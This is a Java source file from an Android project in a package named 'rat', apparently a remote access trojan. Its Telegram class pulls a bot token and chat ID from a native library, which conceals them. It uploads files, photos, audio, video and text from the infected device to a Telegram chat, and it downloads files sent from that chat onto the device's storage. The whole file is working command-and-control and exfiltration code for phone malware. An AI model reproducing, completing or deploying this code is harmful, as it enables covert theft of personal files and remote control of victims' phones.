package com.x.rat;

import android.os.Environment;
import org.json.JSONObject;
import java.io.*;
import java.net.*;

public class Telegram {

    static { System.loadLibrary("rat"); }
    public static native String getBotToken();
    public static native String getChatId();

    public static final String CHAT = getChatId();
    public static final String API = "https://api.telegram.org/bot" + getBotToken();

    private static final int MAX = 4000;

    public static String httpGet(String url) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(65000);
        BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
        StringBuilder sb = new StringBuilder();
        String l;
        while ((l = r.readLine()) != null) sb.append(l).append('\n');
        r.close();
        return sb.toString();
    }

    // Updated to send HTML formatted text
    public static void sendText(long chat, String text) {
        if (text == null) text = "";
        if (text.isEmpty()) text = "(empty)";
        for (int i = 0; i < text.length(); i += MAX) {
            int end = Math.min(i + MAX, text.length());
            try {
                String url = API + "/sendMessage?chat_id=" + chat
                           + "&parse_mode=HTML" // ENABLE HTML
                           + "&text=" + URLEncoder.encode(text.substring(i, end), "UTF-8");
                httpGet(url);
            } catch (Exception ignored) {}
        }
    }

    // NEW: Send message with Inline Keyboard buttons
    public static void sendMenu(long chat, String text, String jsonKeyboard) {
        try {
            String url = API + "/sendMessage?chat_id=" + chat
                       + "&parse_mode=HTML"
                       + "&reply_markup=" + URLEncoder.encode(jsonKeyboard, "UTF-8")
                       + "&text=" + URLEncoder.encode(text, "UTF-8");
            httpGet(url);
        } catch (Exception e) {
            sendText(chat, "menu err: " + e.getMessage());
        }
    }

    // NEW: Answer callback query to remove the loading spinner on buttons
    public static void answerCallback(String callbackId, String text) {
        try {
            httpGet(API + "/answerCallbackQuery?callback_query_id=" + callbackId + "&text=" + URLEncoder.encode(text, "UTF-8"));
        } catch (Exception ignored) {}
    }

    public static void sendDocument(long chat, File f, String caption) throws Exception {
        sendFile(chat, "sendDocument", "document", f, caption);
    }
    public static void sendPhoto(long chat, File f, String caption) throws Exception {
        sendFile(chat, "sendPhoto", "photo", f, caption);
    }
    public static void sendAudio(long chat, File f, String caption) throws Exception {
        sendFile(chat, "sendAudio", "audio", f, caption);
    }
    public static void sendVideo(long chat, File f, String caption) throws Exception {
        sendFile(chat, "sendVideo", "video", f, caption);
    }

    private static void sendFile(long chat, String method, String field, File f, String caption) throws Exception {
        if (f == null || !f.exists() || f.length() == 0) {
            sendText(chat, "file err: " + (f == null ? "null" : f.getAbsolutePath()));
            return;
        }
        if (f.length() > 49L * 1024 * 1024) {
            sendText(chat, "too big: " + f.length() + "b");
            return;
        }
        String boundary = "----b" + System.currentTimeMillis();
        HttpURLConnection c = (HttpURLConnection) new URL(API + "/" + method).openConnection();
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setConnectTimeout(15000);
        c.setReadTimeout(180000);
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        DataOutputStream out = new DataOutputStream(c.getOutputStream());

        out.writeBytes("--" + boundary + "\r\n");
        out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + chat + "\r\n");

        if (caption != null && !caption.isEmpty()) {
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"parse_mode\"\r\n\r\nHTML\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"caption\"\r\n\r\n");
            out.write(caption.getBytes("UTF-8"));
            out.writeBytes("\r\n");
        }

        out.writeBytes("--" + boundary + "\r\n");
        out.writeBytes("Content-Disposition: form-data; name=\"" + field + "\"; filename=\""
                      + f.getName() + "\"\r\n");
        out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");

        FileInputStream fis = new FileInputStream(f);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) out.write(buf, 0, n);
        fis.close();

        out.writeBytes("\r\n--" + boundary + "--\r\n");
        out.flush();
        out.close();

        int code = c.getResponseCode();
        if (code < 200 || code >= 300) {
            InputStream es = c.getErrorStream();
            if (es != null) {
                BufferedReader r = new BufferedReader(new InputStreamReader(es));
                StringBuilder sb = new StringBuilder();
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                sendText(chat, "http " + code + ": " + sb.toString());
            }
        }
    }

    public static File downloadFromTelegram(String fileId) throws Exception {
        String resp = httpGet(API + "/getFile?file_id=" + fileId);
        JSONObject j = new JSONObject(resp);
        if (!j.optBoolean("ok")) throw new Exception("getFile failed");
        String path = j.getJSONObject("result").getString("file_path");
        String dlUrl = "https://api.telegram.org/file/bot" + getBotToken() + "/" + path;
        File out = new File(Environment.getExternalStorageDirectory(), new File(path).getName());
        HttpURLConnection c = (HttpURLConnection) new URL(dlUrl).openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(120000);
        InputStream in = c.getInputStream();
        FileOutputStream fos = new FileOutputStream(out);
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
        fos.close();
        in.close();
        return out;
    }
                                                               }
